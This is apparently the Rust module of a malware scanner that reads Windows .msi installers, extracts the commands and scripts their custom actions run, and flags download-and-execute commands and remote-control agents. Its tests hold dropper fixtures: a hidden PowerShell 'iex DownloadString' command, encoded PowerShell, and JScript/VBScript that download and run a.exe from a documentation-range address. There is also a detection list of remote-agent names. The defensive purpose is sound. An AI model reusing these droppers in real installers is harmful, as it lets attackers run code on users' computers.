//! Windows Installer packages (.msi): an OLE2 file holding a small database, the programs its custom
//! actions run, and the installed files in cabinets. Read here: the few tables that say what runs
//! during the installation, and every program and file inside, each scanned like a file of its own.
//!
//! Installers run programs, change settings and unpack libraries for a living, so nothing of that
//! counts by itself. What does: a command or script that fetches and runs code, and a remote-control
//! agent that hands the computer to whoever built the package without asking anyone.

use crate::rules::Severity;
use crate::{heur, Finding};
use std::collections::HashMap;
use std::io::{Cursor, Read};
use std::path::PathBuf;
use std::rc::Rc;

/// A string pool over this many entries, or a table over this many rows, is no real installer's.
const MAX_STRINGS: usize = 1_000_000;
const MAX_ROWS: usize = 200_000;
/// The format allows 31 columns; and no more values than this are kept from one table.
const MAX_COLUMNS: usize = 32;
const MAX_CELLS: usize = 1_000_000;
/// Most bytes read from one table stream, and from one embedded file or cabinet.
const TABLE_CAP: u64 = 32 * 1024 * 1024;
const STREAM_CAP: u64 = 100 * 1024 * 1024;

/// Most custom actions looked at; large installers have a few hundred.
const MAX_ACTIONS: usize = 4096;
/// Longest command line, script and total of both looked at. Windows itself stops at 32 KB for a
/// command; a package can refer to one long string thousands of times.
const COMMAND_CAP: usize = 64 * 1024;
const SCRIPT_CAP: usize = 1024 * 1024;
const COMMANDS_CAP: usize = 8 * 1024 * 1024;

fn clip(s: &str, max: usize) -> &str {
    &s[..s.floor_char_boundary(max)]
}

/// The characters of an encoded stream name, two to a UTF-16 unit.
const NAME_CHARS: &[u8; 64] = b"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz._";

/// A stream name as the installer database means it; table streams start with `!`.
fn decode_name(name: &str) -> String {
    let c = |v: u32| NAME_CHARS[(v & 0x3f) as usize] as char;
    let mut out = String::new();
    for ch in name.chars() {
        match ch as u32 {
            v @ 0x3800..0x4800 => out.extend([c(v - 0x3800), c((v - 0x3800) >> 6)]),
            v @ 0x4800..0x4840 => out.push(c(v - 0x4800)),
            0x4840 => out.push('!'),
            _ => out.push(ch),
        }
    }
    out
}

/// One table row: numbers are kept as text, which is all the checks need. Text is shared with the
/// string pool, since thousands of rows may name the same long string.
type Row = Vec<Rc<str>>;

pub struct Msi<'a> {
    file: cfb::CompoundFile<Cursor<&'a [u8]>>,
    /// Decoded name, real path, size.
    streams: Vec<(String, PathBuf, u64)>,
    strings: Vec<Rc<str>>,
    /// Bytes per string reference.
    wide: usize,
    /// Table name to its columns' types, in order.
    columns: HashMap<Rc<str>, Vec<u16>>,
    /// Some of what it runs was not looked at.
    pub partly: bool,
}

/// Reads a package. `None` for other OLE2 files, and for a document that carries an installer's
/// tables beside its own content: Office would open it, so the Office checks must see it.
pub fn open(b: &[u8]) -> Option<Msi<'_>> {
    let file = cfb::CompoundFile::open(Cursor::new(b)).ok()?;
    let streams: Vec<_> = file.walk().filter(|e| e.is_stream()).map(|e| (decode_name(e.name()), e.path().to_path_buf(), e.len())).collect();
    let has = |n: &str| streams.iter().any(|(s, _, _)| s == n);
    // Names in an OLE2 file compare without case. Anything Office would act on, a macro project
    // included, makes it a document whatever tables lie beside it.
    let document = file.walk().any(|e| {
        ["WordDocument", "Workbook", "Book", "PowerPoint Document", "VBA", "_VBA_PROJECT", "_VBA_PROJECT_CUR", "Macros"].iter().any(|n| e.name().eq_ignore_ascii_case(n) || decode_name(e.name()).eq_ignore_ascii_case(n))
    });
    if !has("!_StringPool") || !has("!_StringData") || document {
        return None;
    }
    let mut m = Msi { file, streams, strings: Vec::new(), wide: 2, columns: HashMap::new(), partly: false };
    m.read_strings()?;
    for row in m.rows("_Columns", &[0x0d40, 0x0502, 0x0d40, 0x0502]) {
        let kind: i32 = row[3].parse().unwrap_or(0);
        m.columns.entry(row[0].clone()).or_default().push(kind as u16);
    }
    Some(m)
}

impl Msi<'_> {
    fn stream(&mut self, name: &str, cap: u64) -> Option<Vec<u8>> {
        let path = self.streams.iter().find(|(n, _, _)| n == name)?.1.clone();
        self.read(&path, cap)
    }

    fn read(&mut self, path: &std::path::Path, cap: u64) -> Option<Vec<u8>> {
        let mut out = Vec::new();
        self.file.open_stream(path).ok()?.take(cap).read_to_end(&mut out).ok()?;
        crate::extract::shared_charge(out.len() as u64);
        Some(out)
    }

    /// The string pool: a length and a use count per string, the text of all of them in one stream.
    fn read_strings(&mut self) -> Option<()> {
        let pool = self.stream("!_StringPool", TABLE_CAP)?;
        let data = self.stream("!_StringData", TABLE_CAP)?;
        let pool: Vec<u16> = pool.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).collect();
        // The first pair is the code page; its top bit says references take three bytes.
        self.wide = if pool.get(1)? & 0x8000 != 0 { 3 } else { 2 };
        self.strings.push(Rc::from(""));
        let (mut i, mut at) = (2, 0usize);
        while i + 1 < pool.len() && self.strings.len() < MAX_STRINGS {
            let (mut len, uses) = (pool[i] as usize, pool[i + 1]);
            i += 2;
            if len == 0 && uses != 0 && i + 1 < pool.len() {
                // Longer than 64 KB: the length is in the next pair.
                len = pool[i] as usize | (pool[i + 1] as usize) << 16;
                i += 2;
            }
            let end = at.saturating_add(len).min(data.len());
            // UTF-8 or the package's code page; what the checks look for is ASCII either way.
            self.strings.push(Rc::from(String::from_utf8_lossy(&data[at..end])));
            at = end;
        }
        Some(())
    }

    /// The rows of a table whose columns have these types. Values are stored column by column.
    fn rows(&mut self, table: &str, types: &[u16]) -> Vec<Row> {
        let Some(data) = self.stream(&format!("!{table}"), TABLE_CAP) else { return Vec::new() };
        // Type bits: 0x0800 text (0x0900 alone: a stream, stored as a number), low byte the size.
        let text = |t: u16| t & 0x0800 != 0 && t & !0x1000 != 0x0900;
        let width = |t: u16| if text(t) { self.wide } else if t & !0x1000 == 0x0900 || t & 0xff <= 2 { 2 } else { 4 };
        let row: usize = types.iter().map(|&t| width(t)).sum();
        if row == 0 || types.len() > MAX_COLUMNS {
            return Vec::new();
        }
        let total = data.len() / row;
        let n = total.min(MAX_ROWS).min(MAX_CELLS / types.len());
        // Most numbers in a table are the same few.
        let mut numbers: HashMap<i32, Rc<str>> = HashMap::new();
        let mut out = vec![Vec::with_capacity(types.len()); n];
        let mut start = 0;
        for &t in types {
            let w = width(t);
            for (r, values) in out.iter_mut().enumerate() {
                let cell = &data[start + r * w..start + (r + 1) * w];
                let v = cell.iter().rev().fold(0u32, |v, &c| v << 8 | u32::from(c));
                values.push(if text(t) {
                    self.strings.get(v as usize).unwrap_or(&self.strings[0]).clone()
                } else if w == 2 {
                    numbers.entry(v as i32 - 0x8000).or_insert_with_key(|n| Rc::from(n.to_string())).clone()
                } else {
                    numbers.entry((v ^ 0x8000_0000).cast_signed()).or_insert_with_key(|n| Rc::from(n.to_string())).clone()
                });
            }
            start += w * total;
        }
        out
    }

    fn table(&mut self, name: &str) -> Vec<Row> {
        let Some(types) = self.columns.get(name).cloned() else { return Vec::new() };
        self.rows(name, &types)
    }
}

/// Remote-control agents that, once installed, let their operator in at any time without a prompt.
/// Real products, used by real IT departments, and since 2024 the most common thing fake invoices
/// and "video call updates" install. TeamViewer, AnyDesk and UltraViewer are not here: they show a
/// window with a number to read out.
const REMOTE_AGENTS: &[&str] =
    &["screenconnect client", "connectwise control client", "ateraagent", "action1 agent", "action1_agent", "mesh agent", "meshagent", "netsupport manager client", "simplehelp remote", "fleetdeck agent", "tactical rmm agent", "tacticalagent", "syncro agent", "controlr agent", "pdqconnectagent", "pdq connect agent"];

/// The agent a product name belongs to, as the name says it.
pub(crate) fn remote_agent(product: &str) -> bool {
    let p = product.trim().to_lowercase();
    REMOTE_AGENTS.iter().any(|a| p.starts_with(a))
}

pub(crate) fn remote_agent_finding(product: &str) -> Finding {
    // "ScreenConnect Client (0f3c...)": the number is the operator's, not the reader's concern.
    let product = product.split('(').next().unwrap_or(product).trim();
    heur::finding(
        "builtin.remote_control_agent",
        "remote_control",
        &format!("Tệp này cài {product}: người gửi sẽ xem và điều khiển được máy của bạn bất cứ lúc nào mà không cần hỏi. Chỉ mở nếu chính bộ phận IT của bạn gửi."),
        &format!("This installs {product}: whoever sent it can then see and control your computer at any time without asking. Open it only if your own IT team sent it."),
    )
}

/// What the package runs while installing, as `(script extension, text)`.
fn commands(m: &mut Msi<'_>) -> Vec<(&'static str, String)> {
    let mut props: HashMap<Rc<str>, Rc<str>> = m.table("Property").into_iter().filter(|r| r.len() >= 2).map(|r| (r[0].clone(), r[1].clone())).collect();
    let actions = m.table("CustomAction");
    let kind = |r: &Row| r.get(1).and_then(|t| t.parse::<i32>().ok()).unwrap_or(0) & 0x3f;
    // Type 51 sets a property that a later action uses as its command.
    for r in actions.iter().filter(|r| r.len() >= 4 && kind(r) == 51) {
        props.entry(r[2].clone()).or_insert_with(|| r[3].clone());
    }
    m.partly |= actions.len() > MAX_ACTIONS;
    let fill = |s: &str| {
        let mut out = String::new();
        // What goes in is limited too: "[][][]..." expands to nothing however long it is.
        let mut rest = clip(s, COMMAND_CAP);
        while let Some((before, after)) = rest.split_once('[') {
            out.push_str(clip(before, COMMAND_CAP));
            let (name, tail) = after.split_once(']').unwrap_or((after, ""));
            out.push_str(clip(props.get(name).map_or(name, |v| v), COMMAND_CAP));
            rest = tail;
            if out.len() >= COMMAND_CAP {
                break;
            }
        }
        out.push_str(clip(rest, COMMAND_CAP));
        clip(&out, COMMAND_CAP).to_string()
    };
    let mut out: Vec<(&'static str, String)> = Vec::new();
    let mut total = 0;
    for r in actions.iter().filter(|r| r.len() >= 4).take(MAX_ACTIONS) {
        let (source, target) = (&r[2], &r[3]);
        let before = out.len();
        let value = || props.get(source).map(|v| clip(v, SCRIPT_CAP).to_string()).unwrap_or_default();
        match kind(r) {
            2 | 18 | 34 | 50 => out.push(("bat", fill(&format!("{} {}", if kind(r) == 50 { value() } else { String::new() }, clip(target, COMMAND_CAP))))),
            37 => out.push(("js", clip(target, SCRIPT_CAP).to_string())),
            38 => out.push(("vbs", clip(target, SCRIPT_CAP).to_string())),
            53 => out.push(("js", value())),
            54 => out.push(("vbs", value())),
            // The command itself, set for a library action (WiX's quiet execution) to run.
            51 => out.push(("bat", fill(target))),
            _ => {}
        }
        // What was read and what came of it: either can be large on its own.
        total += source.len().min(COMMAND_CAP) + target.len().min(SCRIPT_CAP) + out[before..].iter().map(|(_, t)| t.len()).sum::<usize>();
        if total >= COMMANDS_CAP || crate::extract::shared_left() == 0 {
            m.partly = true;
            break;
        }
    }
    out
}

/// What one command or script of an installer gives away.
fn judge(ext: &str, text: &str) -> Vec<Finding> {
    if ext == "bat" {
        return heur::installer_command(text);
    }
    let name = format!("a.{ext}");
    let mut f = heur::script_findings(&name, text.as_bytes());
    f.extend(heur::script_shape_findings(&name, text.as_bytes()));
    f
}

pub fn flags(ext: &str, text: &str) -> bool {
    !judge(ext, text).is_empty()
}

/// Every command and script the package runs while installing, for whoever looks into a finding.
pub fn what_it_runs(b: &[u8]) -> Option<Vec<(&'static str, String)>> {
    open(b).map(|mut m| commands(&mut m))
}

/// The shape of a package for the detection report: kinds and counts, no text from inside.
#[derive(Debug, Default, serde::Serialize)]
pub struct Shape {
    /// Custom action types (the low six bits) and how many of each.
    pub actions: std::collections::BTreeMap<i32, usize>,
    pub installed_files: usize,
    pub cabinets: usize,
    /// Extensions of the programs and scripts the installation itself uses.
    pub helpers: Vec<String>,
    pub remote_agent: bool,
    /// The commands it runs, joined, for the report's word flags.
    #[serde(skip)]
    pub commands: String,
}

pub fn shape(b: &[u8]) -> Option<Shape> {
    let mut m = open(b)?;
    let mut s = Shape { installed_files: m.table("File").len(), ..Shape::default() };
    for r in m.table("CustomAction") {
        *s.actions.entry(r.get(1).and_then(|t| t.parse::<i32>().ok()).unwrap_or(0) & 0x3f).or_default() += 1;
    }
    s.remote_agent = m.table("Property").iter().any(|r| r.len() >= 2 && &*r[0] == "ProductName" && remote_agent(&r[1]));
    s.commands = commands(&mut m).into_iter().map(|(_, c)| c).collect::<Vec<_>>().join("\n");
    each_carried(&mut m, |c| {
        match c {
            Carried::Cabinet(..) => s.cabinets += 1,
            Carried::Helper(name, data) => s.helpers.push(format!("{}{}", crate::facts::magic(&data), name.rsplit_once('.').map(|(_, x)| format!(".{}", x.to_ascii_lowercase())).unwrap_or_default())),
        }
        s.helpers.len() < 50
    });
    Some(s)
}

/// Findings of the package's own tables: what runs, and what it installs.
pub fn table_findings(m: &mut Msi<'_>) -> Vec<Finding> {
    let mut out: Vec<Finding> = Vec::new();
    for (ext, text) in commands(m) {
        if crate::extract::out_of_time() {
            m.partly = true;
            break;
        }
        let found = judge(ext, &text);
        for f in found {
            let rule = format!("{}@msi", f.rule);
            if !out.iter().any(|o| o.rule == rule) {
                out.push(Finding { rule, message_vi: format!("Khi cài đặt, tệp này chạy lệnh ẩn. {}", f.message_vi), message_en: f.message_en.map(|m| format!("While installing, this file runs a hidden command. {m}")), ..f });
            }
        }
    }
    let product = m.table("Property").into_iter().find(|r| r.first().is_some_and(|p| &**p == "ProductName")).and_then(|r| r.into_iter().nth(1));
    if let Some(p) = product.filter(|p| remote_agent(p)) {
        out.push(remote_agent_finding(&p));
    }
    debug_assert!(out.iter().all(|f| f.severity == Severity::Suspicious));
    out
}

/// A file carried by the package.
pub enum Carried<'a> {
    /// A cabinet of installed files, with the names they get once installed (by name in the cabinet).
    Cabinet(Vec<u8>, &'a HashMap<String, String>),
    /// A program or script the installation itself uses.
    Helper(String, Vec<u8>),
}

/// Calls `each` with every cabinet and helper, one in memory at a time. False stops.
pub fn each_carried(m: &mut Msi<'_>, mut each: impl FnMut(Carried<'_>) -> bool) {
    // File table: key, component, "SHORT~1.EXE|long name.exe". Cabinets name files by the key.
    let mut names: HashMap<String, String> =
        m.table("File").into_iter().filter(|r| r.len() >= 3 && r[0].len() + r[2].len() <= 1024).map(|r| (r[0].to_string(), r[2].rsplit('|').next().unwrap_or(&r[2]).to_string())).collect();
    // Scripts run from the Binary table or as an installed file carry no extension of their own:
    // the action's type says what they are, and every script check goes by it.
    let mut scripts: HashMap<Rc<str>, &str> = HashMap::new();
    for r in m.table("CustomAction").iter().filter(|r| r.len() >= 4) {
        let kind = r[1].parse::<i32>().unwrap_or(0) & 0x3f;
        if let 5 | 6 | 21 | 22 = kind {
            scripts.insert(r[2].clone(), if kind % 16 == 5 { "js" } else { "vbs" });
        }
    }
    let named = |name: &str, ext: Option<&&str>| match ext {
        Some(e) if !name.to_ascii_lowercase().ends_with(&format!(".{e}")) => format!("{name}.{e}"),
        _ => name.to_string(),
    };
    for (key, name) in names.iter_mut() {
        *name = named(name, scripts.get(key.as_str()));
    }
    let streams: Vec<_> = m.streams.iter().filter(|(n, _, len)| !n.starts_with('!') && *len > 0 && *len <= STREAM_CAP).cloned().collect();
    for (name, path, _) in streams.into_iter().take(2_000) {
        if name.starts_with('\u{5}') {
            continue; // the summary
        }
        let Some(data) = m.read(&path, STREAM_CAP) else { continue };
        let item = if crate::cabinet::is_cab(&data) {
            Carried::Cabinet(data, &names)
        } else if name.starts_with("Icon.") {
            continue; // by its name alone this could be the cabinet
        } else {
            let key = name.strip_prefix("Binary.").unwrap_or(&name);
            Carried::Helper(named(key, scripts.get(key)), data)
        };
        if !each(item) {
            return;
        }
    }
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use std::io::Write;

    fn encode_name(name: &str, table: bool) -> String {
        let v = |c: u8| NAME_CHARS.iter().position(|&x| x == c).map(|p| p as u32);
        let mut out = String::new();
        if table {
            out.push('\u{4840}');
        }
        let b = name.as_bytes();
        let mut i = 0;
        while i < b.len() {
            match (v(b[i]), b.get(i + 1).and_then(|&c| v(c))) {
                (Some(a), Some(c)) => {
                    out.push(char::from_u32(0x3800 + (c << 6 | a)).unwrap());
                    i += 2;
                }
                (Some(a), None) => {
                    out.push(char::from_u32(0x4800 + a).unwrap());
                    i += 1;
                }
                _ => {
                    out.push(b[i] as char);
                    i += 1;
                }
            }
        }
        out
    }

    /// A package with these properties, custom actions (type, source, target), files (key, name) and
    /// extra streams.
    pub fn build(props: &[(&str, &str)], actions: &[(i32, &str, &str)], files: &[(&str, &str)], streams: &[(&str, &[u8])]) -> Vec<u8> {
        let mut pool: Vec<String> = Vec::new();
        let mut id = |s: &str| -> Vec<u8> {
            if s.is_empty() {
                return vec![0, 0]; // no string
            }
            let i = pool.iter().position(|p| p == s).unwrap_or_else(|| {
                pool.push(s.to_string());
                pool.len() - 1
            });
            ((i + 1) as u16).to_le_bytes().to_vec()
        };
        let num = |v: i32| ((v + 0x8000) as u16).to_le_bytes().to_vec();
        const TEXT: i32 = 0x0d48;
        const NUMBER: i32 = 0x0502;
        let tables: [(&str, &[i32]); 3] = [("Property", &[TEXT, TEXT]), ("CustomAction", &[TEXT, NUMBER, TEXT, TEXT]), ("File", &[TEXT, TEXT, TEXT])];
        let columns: Vec<(&str, i32, i32)> = tables.iter().flat_map(|(t, c)| c.iter().enumerate().map(move |(i, &k)| (*t, i as i32 + 1, k))).collect();
        let mut out: Vec<(String, Vec<u8>)> = Vec::new();
        let mut cells = Vec::new();
        cells.extend(columns.iter().flat_map(|c| id(c.0)));
        cells.extend(columns.iter().flat_map(|c| num(c.1)));
        cells.extend(columns.iter().flat_map(|_| id("Column")));
        cells.extend(columns.iter().flat_map(|c| num(c.2)));
        out.push((encode_name("_Columns", true), cells));
        let mut cells: Vec<u8> = props.iter().flat_map(|p| id(p.0)).collect();
        cells.extend(props.iter().flat_map(|p| id(p.1)));
        out.push((encode_name("Property", true), cells));
        let mut cells: Vec<u8> = (0..actions.len()).flat_map(|i| id(&format!("Action{i}"))).collect();
        cells.extend(actions.iter().flat_map(|a| num(a.0)));
        cells.extend(actions.iter().flat_map(|a| id(a.1)));
        cells.extend(actions.iter().flat_map(|a| id(a.2)));
        out.push((encode_name("CustomAction", true), cells));
        let mut cells: Vec<u8> = files.iter().flat_map(|f| id(f.0)).collect();
        cells.extend(files.iter().flat_map(|_| id("Main")));
        cells.extend(files.iter().flat_map(|f| id(f.1)));
        out.push((encode_name("File", true), cells));
        let mut refs = vec![0xe4, 0x04, 0, 0];
        for s in &pool {
            // Longer than 64 KB: an empty length with a use, then the length in the next pair.
            if s.len() > usize::from(u16::MAX) {
                refs.extend_from_slice(&[0, 0, 1, 0]);
                refs.extend_from_slice(&(s.len() as u32).to_le_bytes());
            } else {
                refs.extend_from_slice(&(s.len() as u16).to_le_bytes());
                refs.extend_from_slice(&1u16.to_le_bytes());
            }
        }
        out.push((encode_name("_StringPool", true), refs));
        out.push((encode_name("_StringData", true), pool.concat().into_bytes()));
        out.extend(streams.iter().map(|(n, d)| (encode_name(n, false), d.to_vec())));
        let mut c = cfb::CompoundFile::create(Cursor::new(Vec::new())).unwrap();
        for (name, data) in out {
            c.create_stream(format!("/{name}")).unwrap().write_all(&data).unwrap();
        }
        c.flush().unwrap();
        c.into_inner().into_inner()
    }

    fn text(rows: Vec<Row>) -> Vec<Vec<String>> {
        rows.into_iter().map(|r| r.iter().map(|c| c.to_string()).collect()).collect()
    }

    #[test]
    fn one_long_string_named_by_every_row_costs_its_size_once() {
        // 60,000 rows of the same 60 KB value: 3.6 GB if each row had its own copy.
        let long = "a".repeat(60_000);
        let props = vec![("Name", long.as_str()); 60_000];
        let actions = vec![(34, "x", "[Name][Name][Name][Name]"); 3_000];
        let t = std::time::Instant::now();
        assert_eq!(found(&build(&props, &actions, &[], &[])), ["builtin.archive_partly_checked@msi"]);
        assert!(t.elapsed().as_secs() < 20, "{:?}", t.elapsed());
    }

    #[test]
    fn empty_placeholders_and_endless_columns_cost_little() {
        let t = std::time::Instant::now();
        let long = "[]".repeat(30_000);
        found(&build(&[], &vec![(34, "x", long.as_str()); 20_000], &[], &[]));
        // One long script that every action runs from a property.
        let script = "x = 1\n".repeat(150_000); // 900 KB
        let b = build(&[("S", script.as_str())], &vec![(54, "S", ""); 3_000], &[], &[]);
        let read = commands(&mut open(&b).unwrap()).iter().map(|(_, t)| t.len()).sum::<usize>();
        assert!((COMMANDS_CAP / 2..2 * COMMANDS_CAP).contains(&read), "{read}");
        // Library calls after a long script add nothing to it.
        let mut mixed = vec![(54, "S", "")];
        mixed.extend(vec![(1, "wixca", "Entry"); 300]);
        mixed.push((34, "x", "mshta http://203.0.113.9/a.hta"));
        assert_eq!(found(&build(&[("S", script.as_str())], &mixed, &[], &[])), ["builtin.installer_fetches_code@msi"]);
        // Actions past the limit are not passed over in silence.
        let mut many = vec![(34, "x", "a.exe"); MAX_ACTIONS];
        many.push((34, "x", "mshta http://203.0.113.9/a.hta"));
        assert_eq!(found(&build(&[], &many, &[], &[])), ["builtin.archive_partly_checked@msi"]);
        // A table of thousands of columns is no installer's.
        let b = build(&[("a", "b")], &[], &[], &[]);
        assert!(open(&b).unwrap().rows("Property", &[0x0502; 5000]).is_empty());
        assert!(t.elapsed().as_secs() < 20, "{:?}", t.elapsed());
    }

    #[test]
    fn nothing_hides_behind_a_name() {
        let dropper = br#"var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://203.0.113.9/a.exe");WScript.CreateObject("WScript.Shell").Run("a.exe");"#;
        // A script in the Binary table under a plain key, and a cabinet named like an icon.
        assert_eq!(found(&build(&[], &[(5, "abc", "")], &[], &[("Binary.abc", dropper)])), ["builtin.script_download_run@msi"]);
        let cab = crate::cabinet::tests::build(&[("f1", dropper)], cab::CompressionType::MsZip);
        assert_eq!(found(&build(&[], &[], &[("f1", "a.js")], &[("Icon.data", &cab)])), ["builtin.script_download_run@msi"]);
        // A workbook with an installer's tables beside it is a workbook, in any spelling.
        assert!(open(&build(&[], &[], &[], &[("WORKBOOK", b"x")])).is_none());
    }

    fn found(b: &[u8]) -> Vec<String> {
        crate::scan_named("a.msi", b, None, None).findings.into_iter().map(|f| f.rule).collect()
    }

    #[test]
    fn tables_come_back_as_written() {
        let b = build(&[("ProductName", "Phan mem A"), ("Manufacturer", "B")], &[(34, "TARGETDIR", "notepad.exe a.txt")], &[("fil1", "SETUP~1.EXE|Setup file.exe")], &[]);
        let mut m = open(&b).unwrap();
        assert_eq!(text(m.table("Property")), [["ProductName", "Phan mem A"], ["Manufacturer", "B"]]);
        assert_eq!(text(m.table("CustomAction")), [["Action0", "34", "TARGETDIR", "notepad.exe a.txt"]]);
        assert_eq!(found(&b), Vec::<String>::new());
        // A Word file that also has the tables is Word's to open.
        let doc = build(&[], &[], &[], &[("WordDocument", b"x")]);
        assert!(open(&doc).is_none());
    }

    /// The builder above and the reader could share a mistake: a package written by another library.
    #[test]
    fn packages_written_by_another_library() {
        use ::msi::{Column, Insert, Package, PackageType, Value};
        let mut p = Package::create(PackageType::Installer, Cursor::new(Vec::new())).unwrap();
        p.create_table("Property", vec![Column::build("Property").primary_key().id_string(72), Column::build("Value").localizable().text_string(0)]).unwrap();
        p.create_table(
            "CustomAction",
            vec![
                Column::build("Action").primary_key().id_string(72),
                Column::build("Type").int16(),
                Column::build("Source").nullable().string(72),
                Column::build("Target").nullable().string(255),
                Column::build("ExtendedType").nullable().int32(),
            ],
        )
        .unwrap();
        let long = "x".repeat(70_000);
        let row = |a: &str, b: &str| vec![Value::from(a), Value::from(b)];
        p.insert_rows(Insert::into("Property").rows(vec![row("Alpha", &long), row("ProductName", "Phan mem A")])).unwrap();
        let action = |n: &str, t: i32, c: &str| vec![Value::from(n), Value::Int(t), Value::Null, Value::from(c), Value::Int(-7)];
        p.insert_rows(Insert::into("CustomAction").rows(vec![action("A", 3106, "notepad.exe"), action("B", 34, "cmd.exe")])).unwrap();
        p.write_stream("Binary.helper").unwrap().write_all(b"MZ").unwrap();
        let b = p.into_inner().unwrap().into_inner();
        let mut m = open(&b).unwrap();
        assert_eq!(text(m.table("Property")), [["Alpha", &long], ["ProductName", "Phan mem A"]]);
        assert_eq!(text(m.table("CustomAction")), [["A", "3106", "", "notepad.exe", "-7"], ["B", "34", "", "cmd.exe", "-7"]]);
        assert!(m.streams.iter().any(|(n, _, _)| n == "Binary.helper"));
    }

    #[test]
    fn commands_that_fetch_and_run() {
        let ps = "powershell.exe -w hidden -c \"iex (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')\"";
        assert_eq!(found(&build(&[], &[(34, "TARGETDIR", ps)], &[], &[])), ["builtin.installer_fetches_code@msi"]);
        // The same command put together from properties, for a library to run.
        let split = build(&[("PS", "powershell.exe -enc")], &[(51, "RUN", "[PS] SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA")], &[], &[]);
        assert_eq!(found(&split), ["builtin.installer_fetches_code@msi"]);
        let vbs = "Set x = CreateObject(\"MSXML2.XMLHTTP\"): x.open \"GET\", \"http://203.0.113.9/a.exe\": CreateObject(\"WScript.Shell\").Run \"a.exe\"";
        assert_eq!(found(&build(&[], &[(38, "", vbs)], &[], &[])), ["builtin.script_download_run@msi"]);
        // What honest installers run.
        for ok in ["powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \"[INSTALLDIR]setup.ps1\"", "netsh advfirewall firewall add rule name=\"A\" dir=in action=allow", "\"[INSTALLDIR]app.exe\" --register", "rundll32.exe url.dll,FileProtocolHandler https://example.com/thanks"] {
            assert!(found(&build(&[], &[(34, "INSTALLDIR", ok)], &[], &[])).is_empty(), "{ok}");
        }
    }

    #[test]
    fn files_inside_are_scanned_under_their_real_names() {
        let dropper = br#"var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://203.0.113.9/a.exe");WScript.CreateObject("WScript.Shell").Run("a.exe");"#;
        let cab = crate::cabinet::tests::build(&[("fil1", dropper), ("fil2", b"hello")], cab::CompressionType::MsZip);
        let b = build(&[], &[], &[("fil1", "START~1.JS|start here.js"), ("fil2", "readme.txt")], &[("media1.cab", &cab)]);
        let r = crate::scan_named("a.msi", &b, None, None);
        assert_eq!(r.findings[0].rule, "builtin.script_download_run@msi");
        assert!(r.findings[0].message_vi.contains("start here.js"));
        let b = build(&[], &[], &[], &[("Binary.run.js", dropper)]);
        assert_eq!(found(&b), ["builtin.script_download_run@msi"]);
    }

    #[test]
    fn remote_control_agents_are_named() {
        let b = build(&[("ProductName", "ScreenConnect Client (0123456789abcdef)")], &[], &[], &[]);
        let r = crate::scan_named("invoice.msi", &b, None, None);
        assert_eq!(r.findings[0].rule, "builtin.remote_control_agent");
        assert!(r.findings[0].message_vi.contains("ScreenConnect Client:"), "{}", r.findings[0].message_vi);
        assert!(found(&build(&[("ProductName", "TeamViewer")], &[], &[], &[])).is_empty());
    }

    #[test]
    fn damaged_packages_are_read_as_far_as_they_go() {
        let good = build(&[("ProductName", "A")], &[(34, "x", "y")], &[("f", "g")], &[]);
        for i in (0..good.len()).step_by(3) {
            let mut b = good.clone();
            b[i] ^= 0xff;
            found(&b);
        }
        for cut in (0..good.len()).step_by(64) {
            found(&good[..cut]);
        }
    }
}
